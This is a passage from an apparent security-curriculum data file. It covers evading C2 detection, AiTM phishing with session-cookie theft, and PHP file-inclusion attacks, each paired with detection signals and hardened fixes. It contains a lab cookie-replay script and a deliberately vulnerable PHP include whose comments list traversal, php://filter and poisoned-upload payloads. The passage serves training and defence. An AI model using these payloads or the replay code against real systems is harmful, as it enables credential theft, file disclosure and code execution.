          "The redirector serves benign content to sandbox or scanner user-agents and only forwards traffic that matches the operator's expected profile, so automated analysis finds nothing.",
        mitigation:
          "Do not treat a clean sandbox result as a clean verdict. Correlate internal flow records with threat-intel sightings of the redirector IP and with endpoint behaviour on the same host.",
        example:
          "An edge redirector serving benign responses to scanner `User-Agent` probes fools automated sandboxes, requiring correlation with internal `Zeek` flows and host alerts.",
      },
      {
        title: "Fallback Channels After Blocking",
        scenario:
          "Blocking the primary HTTPS destination causes the implant to fail over to a DNS or cloud-API channel, so the original detection appears to have resolved the incident.",
        mitigation:
          "Expect failover: after blocking, watch for new first-seen destinations from the same host and keep the endpoint isolated until the implant is confirmed removed.",
        example:
          "Blocking an `HTTPS` destination triggers failover to secondary `DNS` or cloud-API channels, so responders monitor first-seen egress from the isolated host.",
      },
    ],
    detection: [
      {
        source: "Proxy, Firewall and NetFlow Telemetry",
        signal:
          "Destinations with low inter-arrival and size variance over many connections, especially from server subnets to consumer SaaS or newly registered domains.",
        example:
          "Flow-analytics alert flagging low `gap_cv` and `size_cv` periodicity from a server subnet toward a newly registered or atypical destination.",
      },
      {
        source: "DNS Resolver Logs",
        signal:
          "High-volume queries with long, high-entropy labels to one parent domain, or query volume per host far above its baseline.",
        example:
          "Resolver alert highlighting sustained high-entropy subdomain queries concentrated against a single parent `DNS` zone from one host.",
      },
      {
        source: "TLS Fingerprinting",
        signal:
          "JA4 or JA3S fingerprints that do not match the claimed client, such as a browser user-agent presenting a non-browser TLS stack or an unusual extension order.",
        example:
          "Telemetry alert recording a `JA4` handshake signature inconsistent with the browser client claimed in `User-Agent` metadata.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Stand up a local redirector and a benign lab implant in an isolated network, capture proxy flows and DNS logs, and tune periodicity and entropy detections against known-good SaaS polling traffic.",
      tools: ["Sliver", "Wireshark", "Zeek", "RITA", "JA4+ tooling"],
      verificationSteps: [
        "Confirm the lab beacon destination is flagged by the periodicity query while a browser session to the same host is not.",
        "Confirm Zeek records the connection with the expected byte-ratio and duration profile.",
        "Confirm the DNS channel is flagged by label entropy or per-host volume independently.",
        "Confirm the JA4 fingerprint of the lab implant does not match its claimed browser user-agent.",
      ],
    },
    relatedIds: [52, 54, 98, 99],
  },
  {
    id: 125,
    slug: "125-phishing-aitm-token-theft",
    stageId: 10,
    title: "Phishing, Adversary-in-the-Middle Proxies & Session Token Theft",
    type: "Offensive",
    difficulty: "Advanced",
    summary:
      "Executing and defeating modern credential phishing: reverse-proxy adversary-in-the-middle kits that capture session cookies and bypass MFA, device-code and consent phishing, MFA fatigue, and helpdesk-driven recovery abuse, alongside phishing-resistant authentication and token-binding controls.",
    mentalModel:
      "Authentication proves a fact at one moment, while a session is a bearer object valid until it expires. Any phishing design that places the attacker between the user and the real identity provider obtains a valid session after the user completes genuine MFA, so the stolen artifact is the cookie or refresh token rather than the password. The durable fix is not a better password prompt but binding the credential to the origin and the device, so a session captured from a proxy domain is unusable anywhere else.",
    instantExamples: {
      small:
        "A reverse proxy relays live sign-in traffic to capture a bearer session cookie after `MFA` succeeds, whereas origin-bound `FIDO2` checks `clientDataJSON` and rejects the lookalike domain.",
      tricky:
        "Even with `FIDO2` enforced on web logins, an unblocked `device-code` flow or a weakly verified helpdesk `MFA` reset issues a valid session without triggering the origin check.",
    },
    standards: [
      "MITRE ATT&CK: T1566 Phishing (T1566.002), T1557 AiTM, T1539 Steal Web Session Cookie, T1621 MFA Request Generation",
      "NIST SP 800-63B-4: Authenticator Assurance Levels",
      "CISA Phishing-Resistant MFA Guidance",
    ],
    subtopics: [
      {
        title: "Reverse-Proxy Adversary-in-the-Middle Kits",
        explanation:
          "A phishing kit hosts a lookalike domain and proxies every request to the real identity provider, so the victim sees the genuine login page and the real MFA prompt. The kit relays the challenge, receives the real session cookie, and replays it from its own infrastructure.",
        keyMechanism:
          "Because the victim authenticates to the real provider through the proxy, no credential or OTP is forged; the attacker simply copies the resulting session state, so any factor that is not origin-bound is defeated.",
        example:
          "Proxying authentication relays genuine credentials and `OTP` challenges to capture the post-login session cookie, defeating non-origin-bound factors.",
      },
      {
        title: "Device-Code, Consent and Registration Phishing",
        explanation:
          "Device-code phishing convinces a user to enter an attacker-supplied code at the provider's genuine device-login page, granting the attacker a token without any phishing domain. Consent phishing registers an application the user approves, and MFA registration phishing enrols an attacker-controlled authenticator on the victim account.",
        keyMechanism:
          "The user performs a legitimate action on a legitimate page, so the compromise leaves no malicious URL and no credential theft, only an authorisation or registration event.",
        example:
          "Abusing genuine `device-code` or `OAuth` consent workflows obtains valid tokens on the real identity provider domain, bypassing malicious-URL filters.",
      },
      {
        title: "MFA Fatigue and Helpdesk Recovery Abuse",
        explanation:
          "Push bombing sends repeated approval prompts until the user accepts one, and vishing a service desk to reset an enrolled factor removes MFA entirely. Both convert a human process weakness into an authentication bypass.",
        keyMechanism:
          "The attack targets the recovery and enrolment workflow rather than the login flow, and those workflows are typically weaker than the front door they protect.",
        example:
          "Repeated `push MFA` prompts or social-engineered helpdesk resets undermine login controls by targeting the weaker recovery workflow.",
      },
      {
        title: "Phishing-Resistant Authentication and Token Binding",
        explanation:
          "FIDO2 and passkeys bind the credential to the origin via the WebAuthn RP ID, so a proxied domain cannot complete the ceremony. Token binding via DPoP, sender-constrained cookies, Conditional Access token protection, and short session lifetimes limit the value of any captured session.",
        keyMechanism:
          "Origin binding makes a stolen session unusable outside the legitimate origin, converting AiTM from a full account takeover into a failed authentication.",
        example:
          "Combining `WebAuthn` `RP ID` origin binding with `DPoP` or `Conditional Access` token protection blocks both relayed logins and off-device cookie replay.",
      },
    ],
    practicalExample: {
      title: "Reproducing AiTM Session Theft vs. Enforcing Origin-Bound Sessions",
      scenario:
        "A lab tenant has password plus push MFA. The red team demonstrates that a proxied login yields a replayable cookie, and the blue team must show which controls make the captured session worthless.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "aitm-session-replay.mjs",
        code: `// Lab-only: replay a captured session cookie against the identity provider
const capturedCookie = process.env.CAPTURED_SESSION_COOKIE;
const tenantHost = "https://login.lab-tenant.example";

async function replaySession() {
  const response = await fetch(tenantHost + "/api/me/messages", {
    headers: {
      // The captured cookie is a bearer credential: no proof of possession
      cookie: capturedCookie,
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    },
  });

  console.log("status:", response.status);
  const body = await response.text();
  console.log("first 200 chars:", body.slice(0, 200));
  return response.status;
}

replaySession().catch((error) => {
  console.error("replay failed:", error.message);
});`,
        annotation:
          "Demonstrates the core AiTM property: a session cookie captured through a proxy is a bearer token, so replay from an unrelated IP and device succeeds until the session expires or is revoked.",
      },
      hardenedOrDefense: {
        language: "bash",
        filename: "verify-phishing-resistant-baseline.sh",
        code: `#!/usr/bin/env bash
set -euo pipefail

# Verify that authentication is origin-bound and sessions cannot be replayed
echo "== Conditional Access: phishing-resistant strength =="
az rest --method get \\
  --uri "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies" \\
  --query "value[].{name:displayName,state:state,grant:grantControls.builtInControls}" \\
  --output table

echo "== Authentication strengths requiring FIDO2 =="
az rest --method get \\
  --uri "https://graph.microsoft.com/v1.0/policies/authenticationStrengthPolicies" \\
  --query "value[?contains(allowedCombinations[0], 'Fido2')].{name:displayName,id:id}" \\
  --output table

echo "== Token protection and session lifetime =="
az rest --method get \\
  --uri "https://graph.microsoft.com/v1.0/policies/tokenIssuancePolicies" \\
  --query "value[].{id:id,definition:definition}" \\
  --output table

echo "== Legacy auth and device code flow blocks =="
az rest --method get \\
  --uri "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies" \\
  --query "value[?conditions.clientAppTypes[?contains(@,'exchangeActiveSync')]].displayName" \\
  --output json`,
        annotation:
          "Verifies the controls that actually defeat AiTM: an authentication strength that requires FIDO2, token protection bound to the device, and blocks on legacy and device-code client types.",
      },
      walkthrough: [
        "In a lab tenant, demonstrate that a proxied login produces a cookie that can be replayed from a different IP and user-agent.",
        "Enable an authentication strength requiring FIDO2 for privileged roles and repeat the proxy attempt, confirming the ceremony cannot complete on the lookalike origin.",
        "Enable token protection and reduce session lifetime, then confirm the previously replayable cookie now fails.",
        "Block device-code and legacy authentication client types and confirm the device-code phishing path returns an error.",
      ],
    },
    caveats: [
      {
        title: "Push MFA Is Not Phishing-Resistant",
        detail:
          "Any factor the user can be induced to approve on a proxied page, including push, OTP, and SMS, is defeated by AiTM by construction. Only origin-bound credentials such as FIDO2 and passkeys break the proxy model; treating push MFA as sufficient is the central misconception in this class.",
        example:
          "Approving a `push MFA` or `SMS` prompt on a proxied login still yields a replayable session cookie; only origin-bound `FIDO2` breaks the relay.",
      },
      {
        title: "Session Revocation Is Incomplete Without Token Protection",
        detail:
          "Revoking sessions helps, but a stolen refresh token can obtain new access tokens until the refresh token itself is invalidated. Revoke refresh tokens explicitly and enable token protection rather than relying on sign-out alone.",
        example:
          "Ending an active browser session leaves stolen `refresh tokens` valid for new grants until refresh revocation and `token protection` are enforced.",
      },
      {
        title: "Conditional Access Gaps in Break-Glass and Guest Paths",
        detail:
          "Excluded break-glass accounts, guest and B2B identities, and service principals often bypass the policies that protect normal users, and they are exactly the identities an operator pivots to after the front door is closed.",
        example:
          "Excluded break-glass accounts, `B2B` guests, and `service principals` bypass standard `Conditional Access` rules unless governed by dedicated policies.",
      },
    ],
    edgeCases: [
      {
        title: "Passkey Downgrade via Alternative Login Links",
        scenario:
          "The provider still offers a password or OTP path on a secondary URL, so the phishing kit proxies that path and the FIDO2-only policy is bypassed for users who follow it.",
        mitigation:
          "Enforce the phishing-resistant strength at the policy level for all client app types and remove or restrict alternative authentication methods for privileged users.",
        example:
          "Leaving password or `OTP` fallback endpoints active lets an intermediary steer users away from `FIDO2` unless authentication strength blocks downgrades.",
      },
      {
        title: "On-Premises or Hybrid Identity Bypass",
        scenario:
          "A hybrid deployment still accepts legacy on-premises authentication for some applications, so the cloud policy is bypassed through a path that never reaches the identity provider.",
        mitigation:
          "Inventory and block legacy and on-premises authentication paths, and treat hybrid connectors as Tier 0 infrastructure with the same monitoring as domain controllers.",
        example:
          "Legacy on-premises auth paths that skip cloud `Conditional Access` create a blind spot unless blocked and monitored as `Tier 0` infrastructure.",
      },
      {
        title: "Helpdesk Reset After Policy Enforcement",
        scenario:
          "MFA is strong at login, but a convincing service-desk call re-enrols an attacker-controlled factor and the enforcement is undone through the recovery process.",
        mitigation:
          "Apply identity-verification requirements and dual approval to factor reset and re-enrolment, and alert on MFA method changes for privileged accounts as a high-severity event.",
        example:
          "Strict `FIDO2` sign-in rules fail if a service desk re-enrols an authenticator without out-of-band identity proofing and dual approval.",
      },
    ],
    detection: [
      {
        source: "Identity Provider Sign-In Logs",
        signal:
          "Successful sign-ins where the session cookie was issued to one IP or ASN and reused from another, or where the user-agent and TLS fingerprint change mid-session.",
        example:
          "Sign-in telemetry alert flagging a session token issued on one `ASN` and reused immediately from a different network or client fingerprint.",
      },
      {
        source: "Authentication Method and Consent Auditing",
        signal:
          "New MFA method registrations, device-code authentication grants, and OAuth application consents from users or tenants with no prior history.",
        example:
          "Directory audit alert capturing an unexpected `MFA` method enrollment, `device-code` grant, or first-seen `OAuth` app consent.",
      },
      {
        source: "Proxy and DNS Telemetry",
        signal:
          "Internal users resolving lookalike domains that proxy to the real identity provider, and TLS certificates issued for those domains within the last 30 days.",
        example:
          "Egress `DNS` and proxy alert flagging employee lookups to a newly registered lookalike login domain backed by a recent `TLS` certificate.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run an isolated lab tenant with a local proxy kit, demonstrate cookie replay, then enable FIDO2 authentication strength, token protection, and device-code blocking and measure what each control changes.",
      tools: ["Evilginx", "Microsoft Entra ID", "Azure CLI", "mitmproxy", "FIDO2 security key"],
      verificationSteps: [
        "Confirm the captured cookie replays successfully before any control is enabled.",
        "Confirm the WebAuthn ceremony fails on the lookalike origin once FIDO2 strength is enforced.",
        "Confirm token protection causes the replayed session to be rejected.",
        "Confirm a device-code flow attempt is blocked by client app type policy.",
      ],
    },
    relatedIds: [9, 10, 62, 64, 121],
  },
  {
    id: 126,
    slug: "126-lfi-rfi-file-inclusion-abuse",
    stageId: 10,
    title: "Local and Remote File Inclusion, Wrapper Abuse & Log Poisoning",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Exploiting include-style file resolution to read arbitrary files, execute attacker-controlled content through PHP wrappers, filter chains, session and log poisoning, and upload-to-include chaining, then closing the class with constant file maps and strict open_basedir containment.",
    mentalModel:
      "File inclusion is a path-construction flaw that becomes remote code execution because the include mechanism will happily evaluate any file whose contents happen to be valid code. The distinguishing property is that the attacker rarely needs to upload a webshell: logs, session files, temporary uploads, and mail spools are already writable by the application, so the attack converts a read primitive into execution using files that already exist. The fix is to stop constructing paths from input at all.",
    instantExamples: {
      small:
        "Concatenating a request parameter into `include` exposes local files or executes unintended content, whereas mapping input through a fixed `LANG_MAP` closes the vulnerability.",
      tricky:
        "Stripping `../` sequences alone still leaves dynamic `include` calls exposed to stream wrappers like `php://` or writable session files, proving path construction from input must be removed.",
    },
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control and A05 Injection",
      "CWE-98: Improper Control of Filename for Include",
      "CWE-22: Path Traversal",
    ],
    subtopics: [
      {
        title: "Path Traversal and Null-Byte Era Bypasses",
        explanation:
          "Inclusion of a user-supplied path allows traversal with ../ sequences to read or execute arbitrary files. Length limits, null-byte truncation in older runtimes, and double-encoding were historically used to defeat extension-appending filters.",
        keyMechanism:
          "The filesystem resolves the path after the application's filter runs, so any mismatch between what the filter validates and what the runtime opens becomes a bypass.",
        example:
          "Parser mismatches between input filtering and filesystem normalization let traversal escape the base folder unless paths are resolved with `realpath()` against a fixed prefix.",
      },
      {
        title: "PHP Wrapper Abuse and Filter Chains",
        explanation:
          "The php://filter wrapper can base64-encode a target file for disclosure, and chained convert filters can synthesize arbitrary content from an existing file, turning a read-only primitive into code execution without any upload.",
        keyMechanism:
          "Wrappers change how the runtime interprets a path, so a defence that only blocks ../ but permits wrapper schemes leaves the include primitive fully intact.",
        example:
          "Runtime stream wrappers such as `php://` alter how an `include` target is read or transformed, enabling source disclosure even when directory traversal is filtered.",
      },
      {
        title: "Log, Session and Upload Poisoning",
        explanation:
          "When an attacker can write code into a file the application later includes, the include target itself is benign: access logs contain the user-agent string, session files contain serialized input, and upload directories contain attacker files.",
        keyMechanism:
          "The poisoning write and the include read are separate requests, often through different components, so a filter on one endpoint does not stop the chain.",
        example:
          "Separating an application write into access logs or session storage from a subsequent `include` turns file inclusion into code execution without a dedicated upload bug.",
      },
      {
        title: "Containment: Constant Maps and open_basedir",
        explanation:
          "The durable fix is to never build an include path from input: resolve a key through a constant map, or better, autoload by class name. Add open_basedir, disable remote includes, restrict wrapper schemes, and place uploads outside the document root without execute permission.",
        keyMechanism:
          "If the set of includable paths is a fixed, code-defined list, the attacker's input can only select among safe values, which eliminates the primitive rather than filtering it.",
        example:
          "Resolving input strictly through a static `LANG_MAP` alongside `open_basedir`, `allow_url_include=0`, and non-executable upload storage removes attacker path control.",
      },
    ],
    practicalExample: {
      title: "Exploiting a Language-Selector Include vs. Mapping It to Constants",
      scenario:
        "A PHP application loads a language pack by concatenating a request parameter into an include path, and the upload directory sits inside the document root with execute permission.",
      vulnerableOrAttack: {
        language: "php",
        filename: "lang.vulnerable.php",
        code: `<?php
// Vulnerable: request input becomes part of the include path
$lang = $_GET['lang'] ?? 'en';

// Attacker payloads:
//   ?lang=../../../../etc/passwd
//   ?lang=php://filter/convert.base64-encode/resource=../config/database.php
//   ?lang=../../uploads/avatar.php   (poisoned upload)
include __DIR__ . "/lang/" . $lang . ".php";

echo greeting();`,
        annotation:
          "Three distinct primitives from one line: traversal to read files, the php://filter wrapper to disclose source without executing it, and inclusion of an attacker-uploaded file for code execution.",
      },
      hardenedOrDefense: {
        language: "php",
        filename: "lang.hardened.php",
        code: `<?php
declare(strict_types=1);

// Fixed map: input selects a key, never a path
const LANG_MAP = [
    'en' => __DIR__ . '/lang/en.php',
    'pt' => __DIR__ . '/lang/pt.php',
    'es' => __DIR__ . '/lang/es.php',
];

$requested = $_GET['lang'] ?? 'en';
$lang = is_string($requested) && isset(LANG_MAP[$requested]) ? $requested : 'en';

$path = LANG_MAP[$lang];
$real = realpath($path);
$base = realpath(__DIR__ . '/lang');

if ($real === false || $base === false || !str_starts_with($real, $base . DIRECTORY_SEPARATOR)) {
    http_response_code(400);
    exit('invalid language');
}

require $real;

echo greeting();`,
        annotation:
          "Eliminates the primitive instead of filtering it: the parameter can only select a key from a code-defined map, the resolved path is re-validated against the base directory, and no wrapper scheme can reach require.",
      },
      walkthrough: [
        "Reproduce traversal disclosure against the vulnerable lab page and confirm the returned file content.",
        "Reproduce source disclosure with a php://filter chain and confirm the runtime never executes the target file.",
        "Upload a benign marker file and include it to confirm the poisoning chain reaches code execution.",
        "Apply the constant-map fix, set open_basedir, disable remote includes, and confirm all three payloads now return an error.",
      ],
    },
    caveats: [
      {
        title: "Blocking ../ Does Not Close the Class",
        detail:
          "Wrapper schemes, absolute paths, and encoded traversal all bypass a naive ../ filter, and log or session poisoning never uses traversal at all. Only removing attacker control of the path closes the class.",
        example:
          "Filtering `../` substrings fails against `php://` wrappers, absolute paths, and local session files whenever user input still reaches `include`.",
      },
      {
        title: "open_basedir Is a Guardrail, Not a Boundary",
        detail:
          "open_basedir restricts PHP's file functions but does not cover every extension or subprocess path, and a misconfigured value can still include uploaded content. Pair it with a constant map and a non-executable upload directory.",
        example:
          "Setting `open_basedir` alone still permits inclusion of writable files inside the allowed directory unless uploads live outside the web root without execute rights.",
      },
      {
        title: "Framework Template Resolution Reintroduces the Pattern",
        detail:
          "Template engines that accept a user-controlled view or partial name can recreate inclusion even when application code never calls include directly, so review framework-level template selection as part of the same class.",
        example:
          "Passing a request parameter straight into a framework view or partial loader recreates file inclusion even when raw `include` or `require` calls are absent.",
      },
    ],
    edgeCases: [
      {
        title: "Null-Byte Truncation on Legacy Runtimes",
        scenario:
          "An older runtime truncates the path at a null byte, so a payload ending in %00 defeats an appended .php extension and includes an unintended file.",
        mitigation:
          "Treat any runtime old enough to truncate at null bytes as a finding in itself, and validate that rejected paths never reach the include statement.",
        example:
          "Legacy runtimes that truncate strings at embedded null bytes bypass appended `.php` suffixes, making runtime upgrades and constant `LANG_MAP` lookups mandatory.",
      },
      {
        title: "Session File Inclusion After Authentication",
        scenario:
          "The include target is a session file whose contents are influenced by an earlier request, so the poisoning write requires only a normal authenticated action.",
        mitigation:
          "Store sessions outside the include root and never allow session identifiers or session-derived values to reach a path used by include or require.",
        example:
          "Storing authenticated user fields in a session file reachable by a dynamic `include` lets ordinary requests stage content unless sessions sit outside the include root.",
      },
      {
        title: "Upload Directory Inside Document Root",
        scenario:
          "Even with a constant map for the language selector, a second endpoint includes a user-supplied upload name, so the original fix does not cover the sibling path.",
        mitigation:
          "Move uploads outside the document root, strip execute permission, and audit every include and require in the codebase for input-derived paths.",
        example:
          "Hardening one route with `LANG_MAP` leaves the app exposed if a sibling upload or preview endpoint still passes user-supplied filenames into `require`.",
      },
    ],
    detection: [
      {
        source: "Web Application Firewall and Access Logs",
        signal:
          "Requests containing ../ sequences, php:// or data:// wrapper schemes, or encoded traversal in parameters that select templates, languages, or views.",
        example:
          "Edge `WAF` alert flagging `../` traversal markers or `php://` and `data://` wrapper schemes inside template or locale query parameters.",
      },
      {
        source: "File Access and Process Telemetry",
        signal:
          "The web server process reading /etc/passwd, application configuration, or session files, and include or require of files under an upload directory.",
        example:
          "Host file-access alert recording a web worker reading system account files, config secrets, or session files outside its expected `lang/` directory.",
      },
      {
        source: "Static Analysis and Code Review",
        signal:
          "Include, require, and template-selection calls whose argument concatenates request data, flagged by Semgrep or CodeQL path-construction rules.",
        example:
          "Automated `Semgrep` or `CodeQL` rule flagging any `include`, `require`, or template-resolution call whose path concatenates untrusted request data.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local PHP lab page with an input-driven include, exercise traversal, wrapper disclosure, and upload poisoning, then apply the constant-map fix and verify each payload is rejected.",
      tools: ["PHP built-in server", "Burp Suite", "Semgrep", "DVWA"],
      verificationSteps: [
        "Confirm the traversal payload returns file content before the fix and an error after it.",
        "Confirm the php://filter payload discloses source before the fix and is rejected after it.",
        "Confirm the poisoned upload executes before the fix and fails after uploads are moved outside the include root.",
        "Confirm a Semgrep rule flags the vulnerable include and passes the constant-map version.",
      ],
    },
    relatedIds: [15, 16, 81, 84],
  },
];
